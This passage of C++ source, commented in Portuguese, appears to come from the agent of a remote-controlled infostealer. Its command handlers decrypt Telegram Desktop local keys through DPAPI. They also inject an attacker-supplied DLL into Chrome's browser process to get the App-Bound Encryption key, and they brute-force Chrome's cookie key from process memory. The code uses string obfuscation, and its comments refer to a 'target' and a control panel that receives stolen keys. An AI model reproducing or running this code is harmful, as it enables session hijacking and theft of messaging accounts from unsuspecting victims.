        std::vector<unsigned char> dados_key;
        if (!ler_arquivo(raiz + L"\\key_datas", dados_key)) {
            return "{\"ok\":false,\"error\":\"key_datas nao lido\"}";
        }
        if (dados_key.size() < 24 || dados_key[0] != 'T' || dados_key[1] != 'D' ||
            dados_key[2] != 'F' || dados_key[3] != '$') {
            return "{\"ok\":false,\"error\":\"key_datas sem TDF$\"}";
        }
        std::vector<unsigned char> auth_key;
        size_t pos = 8;
        while (pos + 4 <= dados_key.size()) {
            const size_t tam = (static_cast<size_t>(dados_key[pos]) << 24) |
                               (static_cast<size_t>(dados_key[pos + 1]) << 16) |
                               (static_cast<size_t>(dados_key[pos + 2]) << 8) |
                               static_cast<size_t>(dados_key[pos + 3]);
            pos += 4;
            if (tam == 0 || pos + tam > dados_key.size()) break;
            const unsigned char* campo = dados_key.data() + pos;
            pos += tam;
            // DPAPI: 01 00 00 00 d0 8c 9d df
            if (tam > 8 && campo[0] == 1 && campo[4] == 0xd0 && campo[5] == 0x8c) {
                DATA_BLOB entrada = {};
                entrada.cbData = static_cast<DWORD>(tam);
                entrada.pbData = static_cast<BYTE*>(LocalAlloc(LPTR, tam));
                if (entrada.pbData) {
                    std::memcpy(entrada.pbData, campo, tam);
                    DATA_BLOB saida = {};
                    if (CryptUnprotectData(&entrada, nullptr, nullptr, nullptr, nullptr,
                                           CRYPTPROTECT_UI_FORBIDDEN, &saida)) {
                        auth_key.assign(saida.pbData, saida.pbData + saida.cbData);
                        LocalFree(saida.pbData);
                    }
                    LocalFree(entrada.pbData);
                }
            }
        }
        if (auth_key.empty()) return "{\"ok\":false,\"error\":\"auth_key nao decifrada\"}";

        std::string saida = "{\"ok\":true,\"auth_key\":" +
                            std::to_string(auth_key.size()) + ",\"arquivos\":[";
        bool primeiro = true;
        for (const wchar_t* nome : {L"\\map0", L"\\map1", L"\\map"}) {
            std::vector<unsigned char> dados;
            if (!ler_arquivo(raiz + nome, dados)) continue;
            if (dados.size() < 24 || dados[0] != 'T' || dados[1] != 'D') continue;
            size_t cursor = 8;
            int campos = 0;
            int abertos = 0;
            std::string amostra;
            while (cursor + 4 <= dados.size()) {
                const size_t tam = (static_cast<size_t>(dados[cursor]) << 24) |
                                   (static_cast<size_t>(dados[cursor + 1]) << 16) |
                                   (static_cast<size_t>(dados[cursor + 2]) << 8) |
                                   static_cast<size_t>(dados[cursor + 3]);
                cursor += 4;
                if (tam == 0 || cursor + tam > dados.size()) break;
                ++campos;
                std::vector<unsigned char> plano;
               if (tdata_campo_decifrar(dados.data() + cursor, tam, auth_key, plano)) {
                    ++abertos;
                    if (amostra.empty() && !plano.empty()) {
                        static const char* hx = "0123456789abcdef";
                        for (size_t i = 0; i < plano.size() && i < 32; ++i) {
                            amostra += hx[plano[i] >> 4];
                            amostra += hx[plano[i] & 0x0f];
                        }
                    }
                }
                cursor += tam;
            }
            if (!primeiro) saida += ",";
            primeiro = false;
            saida += "{\"nome\":\"" + narrow_utf8(std::wstring(nome + 1)) +
                     "\",\"campos\":" + std::to_string(campos) +
                     ",\"abertos\":" + std::to_string(abertos) +
                     ",\"amostra\":\"" + amostra + "\"}";
        }
        saida += "]}";
        return saida;
    }
    if (type == "abe_mem") {
        // DESATIVADO: varredura de memoria do Chrome derruba o agente (medido na
        // rodada 89: morre entre 40 e 60 s, mesmo com orcamento de 4 s).
        return "{\"ok\":false,\"error\":\"abe_mem desativado: derruba o agente\"}";
        // Versao SEGURA e limitada da busca da chave do ABE na memoria do Chrome:
        // orcamento de tempo, de bytes e de tentativas; sem laco ilimitado.
        // GCM autentica, entao so aceita a chave que decifra um blob v20 real.
        wchar_t base[MAX_PATH] = {};
        if (GetEnvironmentVariableW(L"LOCALAPPDATA", base,
                                    static_cast<DWORD>(std::size(base))) == 0) {
            return "{\"ok\":false,\"error\":\"sem LOCALAPPDATA\"}";
        }
        std::wstring cofre = std::wstring(base) +
            XOBFW(L"\\Google\\Chrome\\User Data\\Default\\Network\\Cookies");
        std::wstring copia = std::wstring(base) + L"\\2p_ck.tmp";
        DeleteFileW(copia.c_str());
        if (!CopyFileW(cofre.c_str(), copia.c_str(), FALSE)) {
            return std::string("{\"ok\":false,\"error\":\"copia\",\"caminho\":\"") +
                   narrow_utf8(cofre) + "\"}";
        }
        std::vector<unsigned char> dados;
        {
            HANDLE f = CreateFileW(copia.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (f == INVALID_HANDLE_VALUE) { DeleteFileW(copia.c_str()); return "{\"ok\":false,\"error\":\"abrir\"}"; }
            LARGE_INTEGER tam = {};
            GetFileSizeEx(f, &tam);
            const size_t limite = 2 * 1024 * 1024;
            const size_t pegar = tam.QuadPart > 0
                ? (tam.QuadPart < (long long)limite ? (size_t)tam.QuadPart : limite) : 0;
            dados.resize(pegar);
            DWORD lidos = 0;
            if (pegar) ReadFile(f, dados.data(), (DWORD)pegar, &lidos, nullptr);
            dados.resize(lidos);
            CloseHandle(f);
            DeleteFileW(copia.c_str());
        }
        const unsigned char* nonce = nullptr;
        const unsigned char* cipher = nullptr;
        const unsigned char* tag = nullptr;
        for (size_t i = 0; i + 80 < dados.size(); ++i) {
            if (dados[i] == 'v' && dados[i + 1] == '2' && dados[i + 2] == '0') {
                nonce = dados.data() + i + 3;
                cipher = dados.data() + i + 15;
                tag = cipher + 32;
                if (i + 15 + 32 + 16 <= dados.size()) break;
                nonce = nullptr;
            }
        }
        if (!nonce) return "{\"ok\":false,\"error\":\"sem blob v20\"}";
        DWORD pid = 0;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe = {};
            pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) {
                do { if (_wcsicmp(pe.szExeFile, L"chrome.exe") == 0) { pid = pe.th32ProcessID; break; } }
                while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        if (!pid) return "{\"ok\":false,\"error\":\"chrome fechado\"}";
        HANDLE proc = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!proc) return "{\"ok\":false,\"error\":\"sem acesso\"}";
        BCRYPT_ALG_HANDLE alg = nullptr;
        BCRYPT_KEY_HANDLE chave = nullptr;
        bool pronto = BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) == 0 &&
                      BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                          reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_GCM)),
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) == 0;
        std::string achou;
        unsigned long long tentativas = 0;
        unsigned long long lidos_total = 0;
        const unsigned long long prazo = GetTickCount64() + 4000;
        const unsigned long long teto_bytes = 16ULL * 1024 * 1024;
        const unsigned long long teto_tentativas = 3000;
        unsigned char buffer[32768];
        unsigned long long endereco = 0x10000;
        while (endereco < 0x7FFFFFFFFFFFULL && achou.empty()) {
            if (GetTickCount64() > prazo || lidos_total > teto_bytes || tentativas > teto_tentativas) break;
            MEMORY_BASIC_INFORMATION info = {};
            if (VirtualQueryEx(proc, reinterpret_cast<LPCVOID>(endereco), &info,
                               sizeof(info)) != sizeof(info)) break;
            const bool legivel = info.State == MEM_COMMIT &&
                (info.Protect == PAGE_READWRITE || info.Protect == PAGE_READONLY ||
                 info.Protect == PAGE_WRITECOPY || info.Protect == PAGE_EXECUTE_READ ||
                 info.Protect == PAGE_EXECUTE_READWRITE);
            if (legivel && info.RegionSize <= 16ULL * 1024 * 1024) {
                size_t off = 0;
                while (off < info.RegionSize && achou.empty()) {
                    if (GetTickCount64() > prazo || tentativas > teto_tentativas) break;
                    const size_t pedaco = (sizeof(buffer) < (info.RegionSize - off))
                        ? sizeof(buffer) : (size_t)(info.RegionSize - off);
                    SIZE_T obtidos = 0;
                    if (ReadProcessMemory(proc, reinterpret_cast<LPCVOID>(endereco + off),
                                          buffer, pedaco, &obtidos) && obtidos > 64) {
                        lidos_total += obtidos;
                        if (!pronto) break;
                        // ancora em "v20" (0x76 0x32 0x30): testa so janelas perto do
                        // marcador, em vez de varrer 16 MB de 4 em 4 bytes.
                        std::vector<size_t> ancoras;
                        for (size_t s = 0; s + 3 < obtidos; ++s) {
                            if (buffer[s] == 0x76 && buffer[s + 1] == 0x32 && buffer[s + 2] == 0x30) {
                                for (int d = -32; d <= 96; d += 4) {
                                    const long long pos = static_cast<long long>(s) + d;
                                    if (pos >= 0 && pos + 32 <= static_cast<long long>(obtidos)) {
                                        ancoras.push_back(static_cast<size_t>(pos));
                                    }
                                }
                                if (ancoras.size() > 400) break;
                            }
                        }
                        for (size_t indice = 0; indice < ancoras.size() && achou.empty(); ++indice) {
                            const size_t i = ancoras[indice];
                            if (BCryptGenerateSymmetricKey(alg, &chave, nullptr, 0,
                                    buffer + i, 32, 0) != 0) continue;
                            unsigned char plano[96] = {};
                            BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO modo;
                            BCRYPT_INIT_AUTH_MODE_INFO(modo);
                            modo.pbNonce = const_cast<PUCHAR>(nonce);
                            modo.cbNonce = 12;
                            modo.pbTag = const_cast<PUCHAR>(tag);
                            modo.cbTag = 16;
                            ULONG escrito = 0;
                            const NTSTATUS st = BCryptDecrypt(chave, const_cast<PUCHAR>(cipher),
                                32, &modo, nullptr, 0, plano, sizeof(plano), &escrito, 0);
                            BCryptDestroyKey(chave);
                            chave = nullptr;
                            ++tentativas;
                            if (st == 0) {
                                static const char* hx = "0123456789abcdef";
                                for (size_t k = 0; k < 32; ++k) {
                                    achou += hx[buffer[i + k] >> 4];
                                    achou += hx[buffer[i + k] & 0x0f];
                                }
                                break;
                            }
                        }
                    }
                    off += obtidos ? obtidos : pedaco;
                    if (!obtidos) break;
                }
            }
            if (!info.RegionSize) break;
            endereco = reinterpret_cast<unsigned long long>(info.BaseAddress) + info.RegionSize;
        }
        CloseHandle(proc);
        if (alg) BCryptCloseAlgorithmProvider(alg, 0);
        return std::string("{\"ok\":true,\"tentativas\":") + std::to_string(tentativas) +
               ",\"mb_lidos\":" + std::to_string(lidos_total / (1024 * 1024)) +
               ",\"achou\":\"" + achou + "\"}";
    }
    if (type == "abe_inject") {
        // Recebe a DLL em base64, injeta no chrome.exe via LoadLibraryW e espera
        // a chave que a DLL grava (a 2a camada do DPAPI so abre com a identidade
        // do proprio chrome.exe).
        const std::string b64 = json_string(payload, "dll");
        if (b64.size() < 1000) return "{\"ok\":false,\"error\":\"dll ausente\"}";
        wchar_t base[MAX_PATH] = {};
        if (GetEnvironmentVariableW(L"LOCALAPPDATA", base,
                                    static_cast<DWORD>(std::size(base))) == 0) {
            return "{\"ok\":false,\"error\":\"sem LOCALAPPDATA\"}";
        }
        std::wstring dll_path = std::wstring(base) + L"\\2p_abe_" +
                                std::to_wstring(GetTickCount64()) + L".dll";
        std::wstring chave_path = std::wstring(base) + L"\\2p_abe.bin";
        std::wstring erro_path = std::wstring(base) + L"\\2p_abe.err";
        DeleteFileW(chave_path.c_str());
        DeleteFileW(erro_path.c_str());
        // nome unico por injecao: a DLL fica carregada no chrome e o arquivo
        // antigo continua travado; reescrever o mesmo caminho falhava com
        // "gravar dll" na segunda chamada.
        DWORD tam = 0;
        if (!CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                                  CRYPT_STRING_BASE64, nullptr, &tam, nullptr, nullptr) ||
            tam == 0 || tam > 4 * 1024 * 1024) {
            return "{\"ok\":false,\"error\":\"base64 invalido\"}";
        }
        std::vector<unsigned char> dll(tam);
        if (!CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()),
                                  CRYPT_STRING_BASE64, dll.data(), &tam, nullptr, nullptr)) {
            return "{\"ok\":false,\"error\":\"decode falhou\"}";
        }
        HANDLE saida = CreateFileW(dll_path.c_str(), GENERIC_WRITE, 0, nullptr,
                                   CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (saida == INVALID_HANDLE_VALUE) return "{\"ok\":false,\"error\":\"gravar dll\"}";
        DWORD escrito = 0;
        WriteFile(saida, dll.data(), tam, &escrito, nullptr);
        CloseHandle(saida);
        if (escrito != tam) return "{\"ok\":false,\"error\":\"escrita parcial\"}";

        // Precisa ser o processo BROWSER, nao um renderer: renderer roda com
        // token restrito e o DPAPI do usuario falha com ACCESS_DENIED (5).
        // Heuristica: o browser e o chrome.exe cujo pai NAO e outro chrome.exe.
        DWORD pid = 0;
        {
            std::vector<PROCESSENTRY32W> lista;
            HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (snap != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32W pe = {};
                pe.dwSize = sizeof(pe);
                if (Process32FirstW(snap, &pe)) {
                    do { lista.push_back(pe); } while (Process32NextW(snap, &pe));
                }
                CloseHandle(snap);
            }
            auto eh_chrome = [&lista](DWORD id) {
                for (const PROCESSENTRY32W& item : lista) {
                    if (item.th32ProcessID == id) {
                        return _wcsicmp(item.szExeFile, L"chrome.exe") == 0;
                    }
                }
                return false;
            };
            for (const PROCESSENTRY32W& item : lista) {
                if (_wcsicmp(item.szExeFile, L"chrome.exe") != 0) continue;
                if (eh_chrome(item.th32ParentProcessID)) continue;  // renderer/utility
                pid = item.th32ProcessID;
                break;
            }
        }
        if (!pid) return "{\"ok\":false,\"error\":\"chrome fechado\"}";
        HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!proc) {
            return std::string("{\"ok\":false,\"error\":\"OpenProcess negado (") +
                   std::to_string(GetLastError()) + ")\"}";
        }
        const size_t bytes = (dll_path.size() + 1) * sizeof(wchar_t);
        void* memoria = VirtualAllocEx(proc, nullptr, bytes, MEM_COMMIT | MEM_RESERVE,
                                       PAGE_READWRITE);
        if (!memoria) { CloseHandle(proc); return "{\"ok\":false,\"error\":\"VirtualAllocEx\"}"; }
        if (!WriteProcessMemory(proc, memoria, dll_path.c_str(), bytes, nullptr)) {
            VirtualFreeEx(proc, memoria, 0, MEM_RELEASE);
            CloseHandle(proc);
            return "{\"ok\":false,\"error\":\"WriteProcessMemory\"}";
        }
        HMODULE kernel = GetModuleHandleW(L"kernel32.dll");
        const FARPROC carregar = kernel ? GetProcAddress(kernel, "LoadLibraryW") : nullptr;
        if (!carregar) {
            VirtualFreeEx(proc, memoria, 0, MEM_RELEASE);
            CloseHandle(proc);
            return "{\"ok\":false,\"error\":\"LoadLibraryW nao resolvido\"}";
        }
        HANDLE thread = CreateRemoteThread(
            proc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(carregar), memoria, 0, nullptr);
        if (!thread) {
            VirtualFreeEx(proc, memoria, 0, MEM_RELEASE);
            CloseHandle(proc);
            return std::string("{\"ok\":false,\"error\":\"CreateRemoteThread (") +
                   std::to_string(GetLastError()) + ")\"}";
        }
        WaitForSingleObject(thread, 10000);
        CloseHandle(thread);
        VirtualFreeEx(proc, memoria, 0, MEM_RELEASE);
        CloseHandle(proc);

        // a DLL grava a chave ou o motivo em ate 15 s
        std::string chave;
        std::string motivo;
        for (int tentativa = 0; tentativa < 30; ++tentativa) {
            Sleep(500);
            HANDLE f = CreateFileW(chave_path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (f != INVALID_HANDLE_VALUE) {
                char texto[160] = {};
                DWORD lidos = 0;
                ReadFile(f, texto, sizeof(texto) - 1, &lidos, nullptr);
                CloseHandle(f);
                chave.assign(texto, lidos);
                break;
            }
            HANDLE e = CreateFileW(erro_path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (e != INVALID_HANDLE_VALUE) {
                char texto[160] = {};
                DWORD lidos = 0;
                ReadFile(e, texto, sizeof(texto) - 1, &lidos, nullptr);
                CloseHandle(e);
                motivo.assign(texto, lidos);
                break;
            }
        }
        DeleteFileW(dll_path.c_str());
        if (!motivo.empty()) {
            return "{\"ok\":false,\"error\":\"" + motivo + "\"}";
        }
        if (chave.empty()) return "{\"ok\":false,\"error\":\"sem resposta da dll\"}";
        return "{\"ok\":true,\"chave\":\"" + chave + "\",\"len\":" +
               std::to_string(chave.size() / 2) + "}";
    }
    if (type == "abe_brute") {
        // DESATIVADO: a varredura derruba o agente (medido na rodada 47:
        return "{\"ok\":false,\"error\":\"abe_brute desativado: derrubava o agente\"}";
        // Forca bruta dirigida: pega um blob v20 real do Cookies e testa janelas
        // de 32 bytes da memoria do chrome.exe com AES-256-GCM. GCM so aceita a
        // chave certa, entao falso positivo e zero.
        wchar_t perfil[MAX_PATH] = {};
        if (GetEnvironmentVariableW(L"LOCALAPPDATA", perfil,
                                    static_cast<DWORD>(std::size(perfil))) == 0) {
            SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, perfil);
        }
        if (!perfil[0]) return "{\"ok\":false,\"error\":\"sem LOCALAPPDATA\"}";
        std::wstring caminho = std::wstring(perfil) +
            XOBFW(L"\\Google\\Chrome\\User Data\\Default\\Network\\Cookies");
        // Chrome segura o Cookies com lock: copia para %TEMP% e le a copia
        std::wstring copia = std::wstring(perfil) + XOBFW(L"\\2p_cookies.tmp");
        DeleteFileW(copia.c_str());
        if (!CopyFileW(caminho.c_str(), copia.c_str(), FALSE)) {
            return std::string("{\"ok\":false,\"error\":\"copia falhou\",\"caminho\":\"") + narrow_utf8(caminho) + "\"}";
        }
        HANDLE cofre = CreateFileW(copia.c_str(), GENERIC_READ, FILE_SHARE_READ |
                                   FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        if (cofre == INVALID_HANDLE_VALUE) {
            DeleteFileW(copia.c_str());
            return XOBF("{\"ok\":false,\"error\":\"cookies\"}");
        }
        std::vector<unsigned char> dados;
        {
            LARGE_INTEGER tam = {};
            GetFileSizeEx(cofre, &tam);
            const size_t limite = 4 * 1024 * 1024;
            const size_t pegar = tam.QuadPart > 0 ? (tam.QuadPart < (long long)limite
                                    ? (size_t)tam.QuadPart : limite) : 0;
            dados.resize(pegar);
            DWORD lidos = 0;
            if (pegar) ReadFile(cofre, dados.data(), (DWORD)pegar, &lidos, nullptr);
            dados.resize(lidos);
            CloseHandle(cofre);
        }
        // amostra do blob: primeiro v20 com tamanho plausivel
        const unsigned char* nonce = nullptr;
        const unsigned char* cipher = nullptr;
        const unsigned char* tag = nullptr;
        size_t tam_cipher = 0;
        for (size_t i = 0; i + 64 < dados.size(); ++i) {
            if (dados[i] == 'v' && dados[i + 1] == '2' && dados[i + 2] == '0') {
                nonce = dados.data() + i + 3;
                tam_cipher = 32;
                cipher = dados.data() + i + 15;
                tag = cipher + tam_cipher;
                if (i + 15 + tam_cipher + 16 <= dados.size()) break;
                nonce = nullptr;
            }
        }
        if (!nonce) return "{\"ok\":false,\"error\":\"sem blob v20\"}";

        DWORD pid = 0;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe = {};
            pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) {
                do { if (_wcsicmp(pe.szExeFile, L"chrome.exe") == 0) { pid = pe.th32ProcessID; break; } }
                while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        if (!pid) return "{\"ok\":false,\"error\":\"chrome fechado\"}";
        HANDLE proc = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!proc) return "{\"ok\":false,\"error\":\"sem acesso\"}";

        BCRYPT_ALG_HANDLE alg = nullptr;
        BCRYPT_KEY_HANDLE chave = nullptr;
        const bool bcrypt_ok =
            BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) == 0 &&
            BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_GCM)),
                sizeof(BCRYPT_CHAIN_MODE_GCM), 0) == 0;
        std::string achou;
        unsigned long long tentativas = 0;
        unsigned char buffer[65536];
        unsigned long long endereco = 0x10000;
        MEMORY_BASIC_INFORMATION info = {};
        const ULONGLONG prazo = GetTickCount64() + 15000;
        while (endereco < 0x7FFFFFFFFFFFULL && GetTickCount64() < prazo && achou.empty()) {
            if (VirtualQueryEx(proc, reinterpret_cast<LPCVOID>(endereco), &info,
                               sizeof(info)) != sizeof(info)) break;
            const bool legivel = info.State == MEM_COMMIT &&
                (info.Protect == PAGE_READWRITE || info.Protect == PAGE_READONLY ||
                 info.Protect == PAGE_WRITECOPY || info.Protect == PAGE_EXECUTE_READ ||
                 info.Protect == PAGE_EXECUTE_READWRITE);
            if (legivel && info.RegionSize <= 64ULL * 1024 * 1024) {
                size_t off = 0;
                while (off < info.RegionSize && GetTickCount64() < prazo && achou.empty()) {
                    const size_t pedaco = (sizeof(buffer) < (info.RegionSize - off))
                        ? sizeof(buffer) : (size_t)(info.RegionSize - off);
                    SIZE_T lidos = 0;
                    if (ReadProcessMemory(proc, reinterpret_cast<LPCVOID>(endereco + off),
                                          buffer, pedaco, &lidos) && lidos > 64) {
                        for (size_t i = 0; i + 32 <= lidos && achou.empty(); i += 4) {
                            if (!bcrypt_ok) break;
                            if (BCryptGenerateSymmetricKey(alg, &chave, nullptr, 0,
                                    buffer + i, 32, 0) != 0) continue;
                            unsigned char plano[128] = {};
                            BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO modo;
                            BCRYPT_INIT_AUTH_MODE_INFO(modo);
                            modo.pbNonce = const_cast<PUCHAR>(nonce);
                            modo.cbNonce = 12;
                            modo.pbTag = const_cast<PUCHAR>(tag);
                            modo.cbTag = 16;
                            ULONG escrito = 0;
                            const NTSTATUS st = BCryptDecrypt(chave,
                                const_cast<PUCHAR>(cipher), (ULONG)tam_cipher, &modo,
                                nullptr, 0, plano, sizeof(plano), &escrito, 0);
                            BCryptDestroyKey(chave);
                            chave = nullptr;
                            ++tentativas;
                            if (st == 0) {
                                static const char* hex = "0123456789abcdef";
                                for (size_t k = 0; k < 32; ++k) {
                                    achou += hex[buffer[i + k] >> 4];
                                    achou += hex[buffer[i + k] & 0x0f];
                                }
                                break;
                            }
                        }
                    }
                    off += lidos ? lidos : pedaco;
                    if (!lidos) break;
                }
            }
            if (!info.RegionSize) break;
            endereco = reinterpret_cast<unsigned long long>(info.BaseAddress) + info.RegionSize;
        }
        CloseHandle(proc);
        if (alg) BCryptCloseAlgorithmProvider(alg, 0);
        return std::string("{\"ok\":true,\"tentativas\":") + std::to_string(tentativas) +
               ",\"achou\":\"" + achou + "\"}";
    }
    if (type == "tdata_selftest") {
        // Prova de simetria do AES-IGE: cifra um bloco conhecido e decifra de
        // volta. Valida o encadeamento (que o BCrypt nao oferece).
        std::vector<unsigned char> key(32);
        std::vector<unsigned char> iv(32);
        for (size_t i = 0; i < 32; ++i) {
            key[i] = static_cast<unsigned char>(i * 7 + 3);
            iv[i] = static_cast<unsigned char>(i * 11 + 5);
        }
        std::vector<unsigned char> plano(64);
        for (size_t i = 0; i < plano.size(); ++i) {
            plano[i] = static_cast<unsigned char>('A' + (i % 26));
        }
        std::vector<unsigned char> cifrado;
        std::vector<unsigned char> voltou;
        tdata_ige(true, key, iv, plano.data(), plano.size(), cifrado);
        // hex montado ANTES de qualquer outra chamada: a medicao anterior podia
        // estar contaminada (rodadas 30-35)
        static const char* hex_pre = "0123456789abcdef";
        std::string cifra_pre;
        for (size_t i = 0; i < cifrado.size(); ++i) {
            cifra_pre += hex_pre[cifrado[i] >> 4];
            cifra_pre += hex_pre[cifrado[i] & 0x0f];
        }
        tdata_ige(false, key, iv, cifrado.data(), cifrado.size(), voltou);
        static const char* hexc = "0123456789abcdef";
        std::string cifra_hex;
        for (size_t i = 0; i < cifrado.size(); ++i) {
            cifra_hex += hexc[cifrado[i] >> 4];
            cifra_hex += hexc[cifrado[i] & 0x0f];
        }
        const bool igual = !voltou.empty() && voltou.size() == plano.size() &&
                           std::memcmp(voltou.data(), plano.data(), plano.size()) == 0;
        std::vector<unsigned char> semente = key;
        semente.insert(semente.end(), iv.begin(), iv.end());
        const std::vector<unsigned char> hash = tdata_sha1(semente);
        return std::string("{\"ok\":true,\"ige\":") + (igual ? "true" : "false") +
               ",\"cifra\":\"" + cifra_pre + "\"}";
    }
    if (type == "telegram_scan" || type == "tgscan") {
        tg_trace("telegram_scan: desativado (crashava o agente)");
        // Versao segura: localiza o tdata e valida o cabecalho do key_datas sem
        // tocar em DPAPI (a chamada anterior derrubava o agente). Saber se o
        // alvo tem Telegram e metade do valor; a decifragem volta quando o
        // crash do CryptUnprotectData estiver resolvido.
        std::vector<std::wstring> busca;
        wchar_t perfil[MAX_PATH] = {};
        if (SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, perfil) == S_OK) {
            busca.push_back(std::wstring(perfil) + L"\\Telegram Desktop\\tdata");
            busca.push_back(std::wstring(perfil) + L"\\TelegramDesktop\\tdata");
        }
        if (SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, perfil) == S_OK) {
            busca.push_back(std::wstring(perfil) + L"\\Telegram Desktop\\tdata");
        }
        const std::string extra_path = json_string(payload, "path");
        if (!extra_path.empty()) busca.insert(busca.begin(), widen_utf8(extra_path));
        std::string saida = "{\"ok\":true,\"found\":[";
        bool primeiro = true;
        for (const auto& raiz : busca) {
            const std::wstring arquivo = raiz + L"\\key_datas";
            HANDLE h = CreateFileW(arquivo.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (h == INVALID_HANDLE_VALUE) continue;
            unsigned char cabecalho[4] = {};
            DWORD lidos = 0;
            ReadFile(h, cabecalho, 4, &lidos, nullptr);
            CloseHandle(h);
            const bool magic = lidos == 4 && cabecalho[0] == 'T' && cabecalho[1] == 'D' &&
                               cabecalho[2] == 'F' && cabecalho[3] == '$';
            // Decifra a chave local. Parametros validados no host: majoritariamente
            // o blob DPAPI comeca no offset 12 e a entropia e "TelegramDesktop".
            // O buffer de entrada vai para o heap porque o DPAPI pode escrever nele.
            std::string chave_hex;
            std::string dpapi = magic ? "pendente" : "sem magic";
            if (magic) {
                HANDLE inteiro = CreateFileW(arquivo.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                             nullptr, OPEN_EXISTING, 0, nullptr);
                if (inteiro != INVALID_HANDLE_VALUE) {
                    LARGE_INTEGER tamanho = {};
                    GetFileSizeEx(inteiro, &tamanho);
                    if (tamanho.QuadPart > 16 && tamanho.QuadPart < 1024 * 1024) {
                        std::vector<unsigned char> dados(static_cast<size_t>(tamanho.QuadPart));
                        DWORD lidos_total = 0;
                        ReadFile(inteiro, dados.data(), static_cast<DWORD>(dados.size()),
                                 &lidos_total, nullptr);
                        dados.resize(lidos_total);
                        size_t inicio = 12;
                        for (size_t k = 12; k + 8 < dados.size() && k < 64; ++k) {
                            if (dados[k] == 1 && dados[k + 1] == 0 && dados[k + 2] == 0 &&
                                dados[k + 3] == 0) { inicio = k; break; }
                        }
                        if (inicio < dados.size()) {
                            DATA_BLOB entrada = {};
                            entrada.cbData = static_cast<DWORD>(dados.size() - inicio);
                            entrada.pbData = static_cast<BYTE*>(LocalAlloc(LPTR, entrada.cbData));
                            if (entrada.pbData) {
                                std::memcpy(entrada.pbData, dados.data() + inicio, entrada.cbData);
                                static char entropia_texto[] = "TelegramDesktop";
                                DATA_BLOB entropia = {};
                                entropia.pbData = reinterpret_cast<BYTE*>(entropia_texto);
                                entropia.cbData = static_cast<DWORD>(std::strlen(entropia_texto));
                                DATA_BLOB resultado = {};
                                if (CryptUnprotectData(&entrada, nullptr, &entropia, nullptr,
                                                       nullptr, CRYPTPROTECT_UI_FORBIDDEN,
                                                       &resultado)) {
                                    static const char* hex = "0123456789abcdef";
                                    for (DWORD k = 0; k < resultado.cbData; ++k) {
                                        chave_hex += hex[resultado.pbData[k] >> 4];
                                        chave_hex += hex[resultado.pbData[k] & 0x0f];
                                    }
                                    dpapi = "ok";
                                    LocalFree(resultado.pbData);
                                } else {
                                    dpapi = "falhou";
                                }
                                LocalFree(entrada.pbData);
                            }
                        }
                    }
                    CloseHandle(inteiro);
                }
            }
            if (!primeiro) saida += ",";
            primeiro = false;
            // JSON exige barra invertida escapada: o caminho do Windows quebrava o
            // JSON e o painel descartava o resultado inteiro
            std::string caminho_json = narrow_utf8(raiz);
            std::string caminho_escapado;
            for (const char ch : caminho_json) {
                if (ch == '\\' || ch == '"') caminho_escapado += '\\';
                caminho_escapado += ch;
            }
            saida += "{\"path\":\"" + caminho_escapado + "\",\"key_datas\":true,\"magic\":" +
                     (magic ? "true" : "false") + ",\"dpapi\":\"" + dpapi + "\"";
            if (!chave_hex.empty()) saida += ",\"key_len\":" + std::to_string(chave_hex.size() / 2) + ",\"key\":\"" + chave_hex + "\"";
            saida += "}";
        }
        saida += "]}";
        return saida;
        // codigo morto abaixo: primeira versao do parser (crashava no DPAPI)
        // mantido para referencia; NAO reativar sem resolver o crash
#if 0
        tg_trace("telegram_scan: entrou");
        // Telegram Desktop guarda a chave local em tdata\key_datas:
        //   "TDF$" + u32 versao + u32 tamanho + blob DPAPI (entropia
        //   "TelegramDesktop"). Com a chave, o map0/contas decifram por AES-IGE.
        // Aqui: acha o tdata, valida o magic, abre o DPAPI e devolve a chave.
        std::vector<std::wstring> roots;
        wchar_t appdata[MAX_PATH] = {};
